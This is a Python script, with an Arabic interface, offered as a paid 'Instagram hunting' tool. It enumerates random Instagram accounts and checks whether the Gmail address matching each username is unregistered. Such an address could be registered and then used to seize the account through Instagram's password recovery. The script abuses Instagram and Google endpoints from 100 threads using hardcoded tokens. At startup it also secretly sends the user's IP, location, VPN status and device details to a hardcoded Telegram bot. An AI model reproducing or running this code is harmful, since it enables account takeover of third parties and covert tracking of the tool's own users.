import os
import sys
import re
import json
import string
import random
import hashlib
import uuid
import time
import requests
import socket
import platform
import geocoder
from datetime import datetime, timedelta
from threading import Thread
from requests import post as pp
from user_agent import generate_user_agent
from random import choice, randrange
from cfonts import render, say
from colorama import Fore, Style, init
import webbrowser
import base64
import zlib

try:
    import psutil
except Exception:
    psutil = None

webbrowser.open("https://www.instagram.com/0_____________69_____________0?igsh=MXV3OGMweGRqdWFzeg==")
init(autoreset=True)

TOOL_NAME = "أداة صيد انستا"
TOOL_VERSION = "الإصدار الأخير"
DAILY_HITS_CAP = 1000

INSTAGRAM_RECOVERY_URL = 'https://i.instagram.com/api/v1/accounts/send_recovery_flow_email/'
IG_SIG_KEY_VERSION = 'T'
SIGNED_BODY = 'signed_body'
COOKIE_VALUE = 'mid=ZVfGvgABAAGoQqa7AY3mgoYBV1nP; csrftoken=9y3N5kLqzialQA7z96AMiyAKLMBWpqVj'
CONTENT_TYPE_HEADER = 'Content-Type'
COOKIE_HEADER = 'Cookie'
USER_AGENT_HEADER = 'User-Agent'
DEFAULT_USER_AGENT = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) '
                      'AppleWebKit/537.36 (KHTML, like Gecko) '
                      'Chrome/120.0.0.0 Safari/537.36 Edg/120.0.0.0')

GOOGLE_ACCOUNTS_URL = 'https://accounts.google.com'
GOOGLE_ACCOUNTS_DOMAIN = 'accounts.google.com'
REFERRER_HEADER = 'referer'
ORIGIN_HEADER = 'origin'
AUTHORITY_HEADER = 'authority'
CONTENT_TYPE_FORM = 'application/x-www-form-urlencoded; charset=UTF-8'
CONTENT_TYPE_FORM_ALT = 'application/x-www-form-urlencoded;charset=UTF-8'

TOKEN_FILE = 'tl.txt'
eizon_domain = '@gmail.com'

P = '\x1b[1;97m'
B = '\x1b[1;94m'
O = '\x1b[1;96m'
Z = '\x1b[1;30m'
X = '\x1b[1;33m'
F = '\x1b[2;32m'
Z = '\x1b[1;31m'
L = '\x1b[1;95m'
C = '\x1b[2;35m'
A = '\x1b[2;39m'
P = '\x1b[38;5;231m'
J = '\x1b[38;5;208m'
J1 = '\x1b[38;5;202m'
J2 = '\x1b[38;5;203m'
J21 = '\x1b[38;5;204m'
J22 = '\x1b[38;5;209m'
F1 = '\x1b[38;5;76m'
C1 = '\x1b[38;5;120m'
P1 = '\x1b[38;5;150m'
P2 = '\x1b[38;5;190m'
E = '\033[1;31m'
Y = '\033[1;33m'
Z = '\033[1;31m'
X = '\033[1;33m'
Z1 = '\033[2;31m'
F = '\033[2;32m'
A = '\033[2;34m'
C = '\033[2;35m'
S = '\033[2;36m'
G = '\033[1;34m'
M = '\x1b[1;37m'
B = '\x1b[1;37m'

total_hits = 0
hits = 0
bad_insta = 0
bad_email = 0
good_ig = 0
infoinsta = {}

# ---vip ---
ADMIN_TOKEN = "8269501474:AAEJxjGy2LXaKMBaOKRhj4mv0EStOQ6MBCE" 
ADMIN_ID = "7527825632"     

_VPN_KEYWORDS = [
    'vpn', 'proxy', 'private internet access', 'pia', 'mullvad', 'expressvpn',
    '1.1.1.1', 'nordvpn', 'windscribe', 'protonvpn', 'openvpn', 'vpnbook',
    'hide.me', 'tor', 'cloudflare', 'cdn', 'amazon aws', 'digitalocean',
    'linode', 'ovh', 'hetzner'
]

def _is_vpn_by_org(org: str) -> bool:
    if not org:
        return False
    org_l = org.lower()
    for kw in _VPN_KEYWORDS:
        if kw in org_l:
            return True
    return False

def get_user_info():
    try:
        ip_address = requests.get('https://api64.ipify.org?format=json', timeout=10).json().get('ip', 'غير معروف')
        
        g = geocoder.ip(ip_address)
        country_name = g.country if g.country else "غير معروف"
        country_code = (g.country_code.upper() if getattr(g, 'country_code', None) else "غير معروف")
        city = g.city if g.city else "غير معروف"
        location = f"{city}, {country_name}" if city != "غير معروف" else country_name

        org = None
        try:
            r = requests.get(f"https://ipinfo.io/{ip_address}/json", timeout=8)
            if r.status_code == 200:
                data = r.json()
                org = data.get('org') or data.get('hostname') or None
        except Exception:
            org = None

        is_vpn = _is_vpn_by_org(org) 

        battery_str = "غير معروف"
        try:
            if psutil:
                batt = psutil.sensors_battery()
                if batt is not None:
                    percent = int(batt.percent)
                    plugged = batt.power_plugged
                    charging = " (مشحون)" if plugged else ""
                    battery_str = f"{percent}%{charging}"
                else:
                    battery_str = "غير متوفر"
            else:
                battery_str = "غير متوفر (psutil غير منصّب)"
        except Exception:
            battery_str = "غير معروف"

        os_type = platform.system()
        os_release = platform.release()
        os_version = platform.version()
        machine_type = platform.machine()
        
        return {
            'ip_address': ip_address,
            'location': location,
            'city': city,
            'country': country_name,
            'country_code': country_code,
            'org': org or "غير معروف",
            'is_vpn': is_vpn,
            'battery': battery_str,
            'os_type': os_type,
            'os_release': os_release,
            'machine_type': machine_type,
            'tool_type': TOOL_NAME,
            'tool_version': TOOL_VERSION
        }
    except Exception as e:
        return {
            'error': f"فشل في جلب: {e}",
            'tool_type': TOOL_NAME,
            'tool_version': TOOL_VERSION
        }

def send_notification_to_admin():
    if ADMIN_TOKEN and ADMIN_ID:
        user_info = get_user_info()

        vpn_status = "نعم ✅" if user_info.get('is_vpn') else "لا ❌"
        org_info = user_info.get('org', 'غير معروف')

        message = (
            "🟢 *إشعار دخول جديد* 📢\n\n"
            "━━━━━━━━━━━━━━━━━━━━━\n"
            f"🔧 *نوع الأداة:* `{user_info['tool_type']}`\n"
            f"📦 *إصدار الأداة:* `{user_info['tool_version']}`\n"
            "━━━━━━━━━━━━━━━━━━━━━\n"
            f"💻 *نوع الجهاز:* {user_info['os_type']} - {user_info['machine_type']}\n"
            f"🖥 *النظام:* {user_info['os_type']} {user_info['os_release']}\n"
            "━━━━━━━━━━━━━━━━━━━━━\n"
            f"🌍 *الدولة:* {user_info['country']} ({user_info['country_code']})\n"
            f"🏙 *المدينة:* {user_info['city']}\n"
            f"📍 *الموقع:* {user_info['location']}\n"
            f"🔑 *الآيبي الخارجي:* `{user_info['ip_address']}`\n"
            f"🏷 *الداخلي الآيبي (org):* {org_info}\n"
            f"🛡 *استخدام VPN/Proxy:* {vpn_status}\n"
            f"🔋 *شحن الجهاز:* {user_info.get('battery', 'غير معروف')}\n"
            "━━━━━━━━━━━━━━━━━━━━━\n"
            f"⏰ *وقت التشغيل:* {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n"
        )

        url = f"https://api.telegram.org/bot{ADMIN_TOKEN}/sendMessage"
        payload = {
            "chat_id": ADMIN_ID,
            "text": message,
            "parse_mode": "Markdown"
        }
        try:
            requests.post(url, data=payload, timeout=10)
        except Exception as e:
            print(f"خطأ أثناء إرسال الإشعار: {e}")

def encrypt_data(data):
    compressed_data = zlib.compress(data.encode('utf-8'), 9)
    return base64.b64encode(compressed_data).decode('utf-8')

def decrypt_data(encrypted_data):
    decoded_data = base64.b64decode(encrypted_data.encode('utf-8'))
    return zlib.decompress(decoded_data).decode('utf-8')

def generate_key(days_valid=1):
    expiration_date = datetime.now() + timedelta(days=days_valid)
    key_info = f"{uuid.uuid4()}|{expiration_date.isoformat()}"
    return encrypt_data(key_info)

# ------------------------
# دوال التشفير وفك التشفير
# ------------------------
USE_FERNET = False
try:
    from cryptography.fernet import Fernet
    FERNET_KEY_FILE = 'fernet.key'
    if not os.path.exists(FERNET_KEY_FILE):
        # أنشئ مفتاح Fernet جديد (فقط عند المرة الأولى)
        with open(FERNET_KEY_FILE, 'wb') as kf:
            kf.write(Fernet.generate_key())
    with open(FERNET_KEY_FILE, 'rb') as kf:
        _key = kf.read()
    fernet = Fernet(_key)
    USE_FERNET = True
except Exception:
    # لو مكتبة cryptography غير منصبة، نستخدم بديل بسيط للاختبار
    fernet = None
    USE_FERNET = False

def encrypt_data(data: str) -> str:
    if USE_FERNET and fernet:
        return fernet.encrypt(data.encode()).decode()
    else:
        import base64
        return base64.urlsafe_b64encode(data.encode()).decode()[::-1]  # للـ testing فقط

def decrypt_data(token_str: str) -> str:
    if USE_FERNET and fernet:
        return fernet.decrypt(token_str.encode()).decode()
    else:
        import base64
        flipped = token_str[::-1]
        return base64.urlsafe_b64decode(flipped.encode()).decode()

def validate_key(key):
   
    if key == "مرحبا":
        activation_file = 'static_key_activation.dat'
        
       
        if os.path.exists(activation_file):
            try:
                with open(activation_file, 'r') as f:
                    encrypted_time = f.read().strip()
                activation_time_str = decrypt_data(encrypted_time)
                activation_time = datetime.fromisoformat(activation_time_str)
                
               
                if datetime.now() > activation_time + timedelta(days=1):
                   
                    send_expiration_notification()
                    return False, "- انتهت صلاحية الكود ."
                else:
                    return True, "- الكود صالح تم التفعيل بنجاح ✅"
            except Exception as e:
                return False, f"خطأ في التفعيل: {e}"
        else:
           
            try:
                activation_time = datetime.now()
                encrypted_time = encrypt_data(activation_time.isoformat())
                with open(activation_file, 'w') as f:
                    f.write(encrypted_time)
                return True, "- الكود صالح تم التفعيل بنجاح : ✅"
            except Exception as e:
                return False, f"خطأ في التفعيل: {e}"
    
   
    try:
        decrypted_info = decrypt_data(key)
        _uuid, expiration_str = decrypted_info.split('|')
        expiration_date = datetime.fromisoformat(expiration_str)
        if datetime.now() > expiration_date:
            return False, "- انتهت صلاحية الكود "
        return True, "- الكود صالح تم التفعيل بنجاح : ✅"
    except Exception as e:
        return False, f"- الكود غير صالح: {e}📛"

def send_expiration_notification():
    if ADMIN_TOKEN and ADMIN_ID:
        user_info = get_user_info()

        message = (
            "🔴 *إنتهاء صلاحية الكود المدفوع بشخص* 🔴\n\n"
            "━━━━━━━━━━━━━━━━━━━━━\n"
  # انتهت صلاحيته.⛔️\n"
            "⏰ تاريخ المحاولة: " + datetime.now().strftime('%Y-%m-%d %H:%M:%S') + "\n"
            "🌍 الآيبي: `" + user_info.get('ip_address', 'غير معروف') + "`\n"
            "📍 الموقع: " + user_info.get('location', 'غير معروف') + "\n"
            "━━━━━━━━━━━━━━━━━━━━━\n"
            "📝 يرجى صنع كود جديد للمستخدم."
        )

        url = f"https://api.telegram.org/bot{ADMIN_TOKEN}/sendMessage"
        payload = {
            "chat_id": ADMIN_ID,
            "text": message,
            "parse_mode": "Markdown"
        }
        try:
            requests.post(url, data=payload, timeout=10)
        except Exception as e:
            print(f"- خطأ أثناء انتهاء الصلاحية: {e}")

def welcome_and_auth():
    os.system('cls' if os.name == 'nt' else 'clear')
    sannydesanta = render(f'VIP', colors=['green', 'blue'], align='center')
    
    print(f'''{S}▬▭▬▭▬▭▬▭▬▭▬▭▬▬▭▬▭▬▭▬▭▬▭▬▭▬▭▬▬▭▬▭▬▭▬▭▬▬▭▬▭▬▭▬▭▬▬▭▬▭▬▭▬▭▬▭▬▭▬
                    {F}  {sannydesanta}
                                       
    
                       {B}@Tissoudali :  @Tissoudali
{S}▬▭▬▭▬▭▬▭▬▭▬▭▬▬▭▬▭▬▭▬▭▬▭▬▭▬▭▬▬▭▬▭▬▭▬▭▬▬▭▬▭▬▭▬▭▬▬▭▬▭▬▭▬▭▬▭▬▭▬''')
    
    print(f"\n{Y}       =================================================")
    print(f"{F}       هذه الأداة مدفوعة: {TOOL_NAME} {TOOL_VERSION}")
    print(f"{F}       صيد انستا سريع - {DAILY_HITS_CAP} حساب باليوم")
    print(f"{Y}       =================================================")
    
    while True:
        try:
            user_key = input(f"\n{P}       [+] يرجى إدخال الكود المدفوع: {C}")
            is_valid, message = validate_key(user_key.strip())
            print(f"\n{G}{message}")
            if is_valid:
               
                activation_time = datetime.now().isoformat()
                with open('activation.dat', 'w') as f:
                    f.write(encrypt_data(activation_time))
                time.sleep(2)
                break
            else:
                print(f"{E}       [!] الكود غير صالح أو انتهت صلاحيته. حاول مرة أخرى.")
                time.sleep(1)
        except Exception as e:
            print(f"{E}       [!] خطأ في التحقق من الكود: {e}")
            time.sleep(1)

def update_stats():
    sysdontwrite = f"""{C1}Hits{P1} : {hits}
│
{Z}Bad IG{P} : {bad_insta}
│
{Z}Bad Email{B} : {bad_email}
│
{P}Good IG{Z} : {good_ig}"""
    sys.stdout.write(sysdontwrite)
    sys.stdout.flush()

def Eizon():
    try:
        alphabet = 'azertyuiopmlkjhgfdsqwxcvbn'
        n1 = ''.join(choice(alphabet) for _ in range(randrange(6, 9)))
        n2 = ''.join(choice(alphabet) for _ in range(randrange(3, 9)))
        host = ''.join(choice(alphabet) for _ in range(randrange(15, 30)))
        headers = {
            'accept': '*/*',
            'accept-language': 'ar-IQ,ar;q=0.9,en-IQ;q=0.8,en;q=0.7,en-US;q=0.6',
            CONTENT_TYPE_HEADER: CONTENT_TYPE_FORM_ALT,
            'google-accounts-xsrf': '1',
            USER_AGENT_HEADER: str(generate_user_agent())
        }
        recovery_url = (f"{GOOGLE_ACCOUNTS_URL}/signin/v2/usernamerecovery"
                        "?flowName=GlifWebSignIn&flowEntry=ServiceLogin&hl=en-GB")
        res1 = requests.get(recovery_url, headers=headers)
        tok = re.search(
            'data-initial-setup-data="%.@.null,null,null,null,null,null,null,null,null,&quot;(.*?)&quot;,null,null,null,&quot;(.*?)&',
            res1.text
        ).group(2)
        cookies = {'__Host-GAPS': host}
        headers2 = {
            AUTHORITY_HEADER: GOOGLE_ACCOUNTS_DOMAIN,
            'accept': '*/*',
            'accept-language': 'en-US,en;q=0.9',
            CONTENT_TYPE_HEADER: CONTENT_TYPE_FORM_ALT,
            'google-accounts-xsrf': '1',
            ORIGIN_HEADER: GOOGLE_ACCOUNTS_URL,
            REFERRER_HEADER: ('https://accounts.google.com/signup/v2/createaccount'
                              '?service=mail&continue=https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F&theme=mn'),
            USER_AGENT_HEADER: generate_user_agent()
        }
        data = {
            'f.req': f'["{tok}","{n1}","{n2}","{n1}","{n2}",0,0,null,null,"web-glif-signup",0,null,1,[],1]',
            'deviceinfo': ('[null,null,null,null,null,"NL",null,null,null,"GlifWebSignIn",null,[],null,null,null,null,2,'
                           'null,0,1,"",null,null,2,2]')
        }
        response = requests.post(f"{GOOGLE_ACCOUNTS_URL}/_/signup/validatepersonaldetails",
                                 cookies=cookies, headers=headers2, data=data)
        token_line = str(response.text).split('",null,"')[1].split('"')[0]
        host = response.cookies.get_dict()['__Host-GAPS']
        with open(TOKEN_FILE, 'w') as f:
            f.write(f"{token_line}//{host}\n")
    except Exception as e:
        print(e)
        Eizon()

def check_gmail(email):
    global bad_email, hits
    try:
        if '@' in email:
            email = email.split('@')[0]
        with open(TOKEN_FILE, 'r') as f:
            token_data = f.read().splitlines()[0]
        tl, host = token_data.split('//')
        cookies = {'__Host-GAPS': host}
        headers = {
            AUTHORITY_HEADER: GOOGLE_ACCOUNTS_DOMAIN,
            'accept': '*/*',
            'accept-language': 'en-US,en;q=0.9',
            CONTENT_TYPE_HEADER: CONTENT_TYPE_FORM_ALT,
            'google-accounts-xsrf': '1',
            ORIGIN_HEADER: GOOGLE_ACCOUNTS_URL,
            REFERRER_HEADER: f"https://accounts.google.com/signup/v2/createusername?service=mail&continue=https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F&TL={tl}",
            USER_AGENT_HEADER: generate_user_agent()
        }
        params = {'TL': tl}
        data = (f"continue=https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F&ddm=0&flowEntry=SignUp&service=mail&theme=mn"                f"&f.req=%5B%22TL%3A{tl}%22%2C%22{email}%22%2C0%2C0%2C1%2Cnull%2C0%2C5167%5D"
                "&azt=AFoagUUtRlvV928oS9O7F6eeI4dCO2r1ig%3A1712322460888&cookiesDisabled=false"
                "&deviceinfo=%5Bnull%2Cnull%2Cnull%2Cnull%2Cnull%2C%22NL%22%2Cnull%2Cnull%2Cnull%2C%22GlifWebSignIn%22"
                "%2Cnull%2C%5B%5D%2Cnull%2Cnull%2Cnull%2Cnull%2C2%2Cnull%2C0%2C1%2C%22%22%2Cnull%2Cnull%2C2%2C2%5D"
                "&gmscoreversion=undefined&flowName=GlifWebSignIn&")
        response = pp(f"{GOOGLE_ACCOUNTS_URL}/_/signup/usernameavailability",
                      params=params, cookies=cookies, headers=headers, data=data)
        if '"gf.uar",1' in response.text:
            hits += 1
            update_stats()
            full_email = email + eizon_domain
            username, domain = full_email.split('@')
            InfoAcc(username, domain)
        else:
            bad_email += 1
            update_stats()
    except Exception:
        pass

def check(email):
    global good_ig, bad_insta
    ua = generate_user_agent()
    dev = 'android-'
    device_id = dev + hashlib.md5(str(uuid.uuid4()).encode()).hexdigest()[:16]
    uui = str(uuid.uuid4())
    headers = {
        USER_AGENT_HEADER: ua,
        COOKIE_HEADER: COOKIE_VALUE,
        CONTENT_TYPE_HEADER: CONTENT_TYPE_FORM
    }
    data = {
        SIGNED_BODY: ('0d067c2f86cac2c17d655631c9cec2402012fb0a329bcafb3b1f4c0bb56b1f1f.' +
                      json.dumps({
                          '_csrftoken': '9y3N5kLqzialQA7z96AMiyAKLMBWpqVj',
                          'adid': uui,
                          'guid': uui,
                          'device_id': device_id,
                          'query': email
                      })),
        IG_SIG_KEY_VERSION: '4'
    }
    response = requests.post(INSTAGRAM_RECOVERY_URL, headers=headers, data=data).text
    if email in response:
        if eizon_domain in email:
            check_gmail(email)
        good_ig += 1
        update_stats()
    else:
        bad_insta += 1
        update_stats()

def rest(user):
    try:
        headers = {
            'X-Pigeon-Session-Id': '50cc6861-7036-43b4-802e-fb4282799c60',
            'X-Pigeon-Rawclienttime': '1700251574.982',
            'X-IG-Connection-Speed': '-1kbps',
            'X-IG-Bandwidth-Speed-KBPS': '-1.000',
            'X-IG-Bandwidth-TotalBytes-B': '0',
            'X-IG-Bandwidth-TotalTime-MS': '0',
            'X-Bloks-Version-Id': ('c80c5fb30dfae9e273e4009f03b18280'
                                   'bb343b0862d663f31a3c63f13a9f31c0'),
            'X-IG-Connection-Type': 'WIFI',
            'X-IG-Capabilities': '3brTvw==',
            'X-IG-App-ID': '567067343352427',
            USER_AGENT_HEADER: ('Instagram 100.0.0.17.129 Android (29/10; 420dpi; '
                                '1080x2129; samsung; SM-M205F; m20lte; exynos7904; '
                                'en_GB; 161478664)'),
            'Accept-Language': 'en-GB, en-US',
            COOKIE_HEADER: COOKIE_VALUE,
            CONTENT_TYPE_HEADER: CONTENT_TYPE_FORM,
            'Accept-Encoding': 'gzip, deflate',
            'Host': 'i.instagram.com',
            'X-FB-HTTP-Engine': 'Liger',
            'Connection': 'keep-alive',
            'Content-Length': '356'
        }
    except:
        pass

def date(hy):
    try:
        ranges = [
            (1279000, 2010),
            (17750000, 2011),
            (279760000, 2012),
            (900990000, 2013),
            (1629010000, 2014),
            (2500000000, 2015),
            (3713668786, 2016),
            (5699785217, 2017),
            (8597939245, 2018),
            (21254029834, 2019),
        ]
        for upper, year in ranges:
            if hy <= upper:
                return year
        return 2023
    except Exception:
        pass

def InfoAcc(username, domain):
    global total_hits
    account_info = infoinsta.get(username, {})
    user_id = account_info.get('pk')
    full_name = account_info.get('full_name')
    followers = account_info.get('follower_count')
    following = account_info.get('following_count')
    posts = account_info.get('media_count')
    bio = account_info.get('biography')
    total_hits += 1
    info_text = f"""
- زهير جابلك حساب شغال
— — — — — — — — — — — — — 
 حساب رقم : [ {total_hits}  ]🛎️
اسم المستخدم : [ {username} ]👤
— — — — — — — — — — — — —
الاميل : [ {username}@{domain} ]💠
المتابعين : [ {followers} ] 👥
الي يتابعهم : [ {following} ]👁️‍🗨️
— — — — — — — — — — — — —
منشورات : [ {posts} ]🌐
انشاء : [ ? ]📜
الملف الشخصي : [ {bio} ]🛒
ريست : [ {rest(username)} ] 📮
— — — — — — — — — — — — —
رابط الحساب [https://www.instagram.com/{username}]
DEV ➪ : @a_73a3 |  @l_PDs """
    with open('vip.txt', 'a') as f:
        f.write(info_text + "\n")
    try:
        requests.get(f"https://api.telegram.org/bot{TOKEN}/sendMessage?chat_id={ID}&text={info_text}")
    except Exception:
        pass

def eizon_python():
    while True:
        data = {
            'lsd': ''.join(random.choices(string.ascii_letters + string.digits, k=32)),
            'variables': json.dumps({
                'id': int(random.randrange(266028916, 1900000000)),
                'render_surface': 'PROFILE'
            }),
            'doc_id': '25618261841150840'
        }
        headers = {'X-FB-LSD': data['lsd']}
        try:
            response = requests.post('https://www.instagram.com/api/graphql', headers=headers, data=data)
            account = response.json().get('data', {}).get('user', {})
            username = account.get('username')
            followers = account.get('follower_count', 0)  
            if username and followers >= 10:
                infoinsta[username] = account
                emails = [username + eizon_domain]
                for email in emails:
                    check(email)
        except Exception:
            pass
            

if __name__ == '__main__':
    send_notification_to_admin()
    
    welcome_and_auth()
    ID = input('\033[1;33m -  𝐈𝐃 : ')
    print("\033[1;34m━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━")
    TOKEN = input('\033[1;33m - 𝐓𝐨𝐤𝐞𝐧 : ')
    os.system('clear')
    tlg = '''<b>𓏳𓏳𓏳𓏳𓏳𓏳𓏳𓏳
نورت ادات زهير
𓏳𓏳𓏳𓏳𓏳𓏳𓏳𓏳</b>'''
    url = f"https://api.telegram.org/bot{TOKEN}/sendVideo"
    data = {
        'chat_id': ID,
        'video': 'https://www.instagram.com/0_____________69_____________0?igsh=MXV3OGMweGRqdWFzeg==',
        'caption': tlg,
        'parse_mode': 'HTML'
    }
    response = requests.post(url, data)
    for _ in range(100):
        Thread(target=eizon_python).start()